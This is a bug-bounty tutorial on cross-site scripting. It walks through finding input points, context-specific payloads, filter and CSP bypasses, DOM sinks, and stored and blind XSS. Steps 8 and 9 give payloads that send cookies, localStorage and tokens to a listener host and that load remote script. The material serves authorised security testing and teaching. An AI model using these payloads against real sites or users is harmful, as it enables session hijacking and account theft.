# XSS — Cross-Site Scripting

XSS is everywhere, but most of the easy ones get caught by scanners before you arrive. The findings that actually pay are the ones in weird contexts — a stored payload in a field the developer never thought would be rendered as HTML, a DOM sink that only triggers under certain conditions, or a filter that looks solid until you find the one encoding trick it doesn't handle.

**CWE:** CWE-79 | **OWASP:** A03:2021 Injection  
**Typical Payout:** $100 (self-XSS, usually OOS) to $5,000+ (stored XSS on admin panel)

---

## The Three Types — and Why They Matter Differently

**Reflected XSS** — your payload is in the URL, echoed back in the response. Requires the victim to click your link. Medium impact unless it bypasses CSRF protection or the app is heavily used.

**Stored XSS** — your payload is saved in the database and rendered to anyone who views the page. No victim interaction required beyond normal app use. If it fires in an admin panel, it's Critical. If it fires for all users, it's High.

**DOM-based XSS** — the payload never touches the server. JavaScript on the page reads from a source (like `location.hash`) and passes it to a dangerous sink (like `innerHTML`). Won't show up in the HTML source — you have to read the JS.

---

## Step 1 — Find Where Input Goes

Go through every place the app accepts input and make a list. The ones most people forget:

```
Search boxes              → q=, search=, query=, keyword=
Profile / account fields  → username, bio, company, website URL
Comment and note fields   → content, message, body, description
File upload filenames     → if the filename is displayed back in the UI
Error messages            → invalid input echoed in the response
HTTP headers              → User-Agent, Referer, X-Forwarded-For
Redirect parameters       → next=, return=, redirect=, ref=, url=
JSON fields in responses  → "title", "label", "name" that get rendered in UI
```

Grab historical URLs from Wayback Machine to find parameters you might have missed:

```bash
waybackurls target.com | grep "=" | sort -u > params.txt
cat params.txt | grep -E "search=|q=|query=|name=|redirect=" | head -50
```

---

## Step 2 — Confirm Reflection Before Firing Payloads

Don't jump straight to `<script>alert(1)</script>`. First confirm that your input actually comes back in the response. Use a unique string with no special characters:

```bash
curl -s "https://target.com/search?q=XSSCANARY12345" | grep "XSSCANARY12345"
```

If you see it — great, now check *where* in the HTML it appears. That context determines everything.

---

## Step 3 — Read the Context

Your payload needs to match where the input lands in the page. Getting this wrong is why people's payloads don't fire.

**In an HTML tag body:**
```html
<p>Hello YOURINPUT</p>
```
You can inject new tags: `<img src=x onerror=alert(1)>`

**Inside a quoted attribute:**
```html
<input value="YOURINPUT">
```
You need to break out first: `"><img src=x onerror=alert(1)>`

**Inside a JavaScript string:**
```html
<script>var name = "YOURINPUT";</script>
```
Break the string: `"; alert(1);//`

**Inside a template literal:**
```html
<script>var msg = `Hello YOURINPUT`;</script>
```
Template injection: `${alert(1)}`

**Inside an href or src:**
```html
<a href="YOURINPUT">click</a>
```
JavaScript URI: `javascript:alert(1)`

**Inside an HTML comment:**
```html
<!-- YOURINPUT -->
```
Close and inject: `--> <img src=x onerror=alert(1)> <!--`

---

## Step 4 — Core Payloads

### Start simple

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
```

### When angle brackets are blocked

```html
" autofocus onfocus=alert(1) x="
" onmouseover=alert(1) x="
javascript:alert(1)
```

### Alternative tags when `<script>` is filtered

```html
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<input autofocus onfocus=alert(1)>
<svg><script>alert(1)</script></svg>
<iframe srcdoc="<script>alert(1)</script>">
```

---

## Step 5 — Bypassing Filters

Filters almost always have gaps. Here's what to try when basic payloads are blocked:

**Case variation** — some filters are case-sensitive:
```html
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>
```

**No quotes** — some filters strip quotes but not the event itself:
```html
<img src=x onerror=alert(1)>
```

**Null byte injection:**
```html
<scr%00ipt>alert(1)</scr%00ipt>
```

**Comment insertion:**
```html
<scr<!---->ipt>alert(1)</scr<!---->ipt>
```

**Newline in tag:**
```html
<img src=x
onerror=alert(1)>
```

**URL encoding:**
```html
%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

**Double encoding:**
```html
%253Cscript%253Ealert(1)%253C%252Fscript%253E
```

**Hex encoding in JS context:**
```html
<script>eval('\x61\x6c\x65\x72\x74\x28\x31\x29')</script>
```

---

## Step 6 — DOM-Based XSS

DOM XSS doesn't show up in the HTML source — the server response is clean. The payload is handled entirely by JavaScript running in the browser.

**Common sources** (where attacker input enters the page):
```
location.hash       →  everything after # in the URL
location.search     →  the ?query=... part
location.pathname   →  /this/part/of/the/url
document.referrer
window.name
```

**Common sinks** (where execution happens):
```javascript
element.innerHTML = input     // classic
document.write(input)
eval(input)
setTimeout(input, 1000)
element.setAttribute('href', input)
location.href = input
```

Search JS files for these patterns:
```bash
curl -s https://target.com/app.js | grep -E "innerHTML|document\.write|eval\(|setTimeout\("
```

Test hash-based DOM XSS directly in the browser URL bar:
```
https://target.com/page#<img src=x onerror=alert(1)>
https://target.com/page#"><script>alert(1)</script>
```

---

## Step 7 — Stored XSS

Stored XSS is the most valuable kind. The payload lives in the database and fires every time someone views the affected page.

Best fields to test:

- Profile: username, bio, website URL, company name
- Comments and reviews: any rich text field
- Support ticket subject and body
- File upload filenames
- Product or item names
- Webhook error messages that get stored and displayed

```bash
# Inject into a profile bio field
curl -s -X PUT "https://api.target.com/user/profile" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"bio": "<img src=x onerror=alert(document.cookie)>"}'

# Then visit your profile page as another user
# If their browser fires the alert → Stored XSS
```

---

## Step 8 — Steal the Session Token

`alert(1)` proves XSS but doesn't show real impact. For the report, swap it with a token stealer. Set up a listener on [webhook.site](https://webhook.site) or your own server.

```javascript
// Steal cookie
<img src=x onerror="fetch('https://YOUR_LISTENER.com/?c='+document.cookie)">

// Steal localStorage (where JWT tokens often live)
<img src=x onerror="fetch('https://YOUR_LISTENER.com/?t='+localStorage.getItem('token'))">

// Grab everything at once
<script>
var d = {
  cookie: document.cookie,
  local: JSON.stringify(localStorage),
  url: location.href
};
fetch('https://YOUR_LISTENER.com/?d=' + btoa(JSON.stringify(d)));
</script>
```

If the session cookie has `HttpOnly` set, you can't steal it directly — but you can still make API requests on the victim's behalf or change their email/password.

---

## Step 9 — Blind XSS

Sometimes the payload fires somewhere you can't see — an admin panel, a back-office tool, a log viewer. Plant payloads in every field that might be viewed by staff.

Good injection points for blind XSS:
- Contact / support forms (an admin reads the tickets)
- User-Agent header (often logged and displayed in admin dashboards)
- Feedback and bug report forms
- Registration fields (admin may view user list)
- Uploaded file names

Use a payload that phones home when it fires:

```html
<img src=x onerror="var s=document.createElement('script');s.src='https://YOUR_SERVER.com/x.js';document.head.appendChild(s)">
```

---

## Step 10 — Quick Scan with Dalfox

Once you've confirmed a reflection manually, run Dalfox to hunt for filter bypasses automatically:

```bash
dalfox url "https://target.com/search?q=test" \
  --header "Cookie: session=YOUR_SESSION" \
  --output results.txt
```

---

## Checklist

```
[ ] Map all input points — URL params, POST body, HTTP headers
[ ] Confirm reflection with canary string before using payloads
[ ] Identify context: HTML / attribute / JS string / URL / comment
[ ] Try basic payload for that context
[ ] If blocked: case variation → encoding → tag alternatives → comment tricks
[ ] Test stored XSS in profile, notes, comments, file names
[ ] Test blind XSS: contact forms, User-Agent, support tickets
[ ] Check JS source for dangerous DOM sinks (innerHTML, eval, document.write)
[ ] Upgrade from alert(1) to cookie/token stealer for real impact
[ ] Check if session cookie has HttpOnly — if yes, demo API action instead
[ ] Is there a CSP? Check if it's bypassable via allowed CDNs or JSONP endpoints
```

---

## Severity Guide

| Scenario | Severity |
|----------|----------|
| Stored — fires on admin panel | Critical |
| Stored — fires for all visitors | High |
| Reflected — victim must be logged in | Medium–High |
| Reflected — works without login | Medium |
| DOM-based — limited user interaction | Low–High (context-dependent) |
| Self-XSS only — attacker sees it, no one else | Info (usually OOS) |

---

## CSP Bypass Quicksheet

```
# Allowed CDN has JSONP endpoint?
<script src="https://allowed-cdn.com/api?callback=alert(1)"></script>

# unsafe-eval is set?
<script>eval(atob('YWxlcnQoMSk='))</script>

# Angular (old versions)?
{{constructor.constructor('alert(1)')()}}

# Nonce is predictable?
<script nonce="PREDICTED_NONCE">alert(1)</script>
```
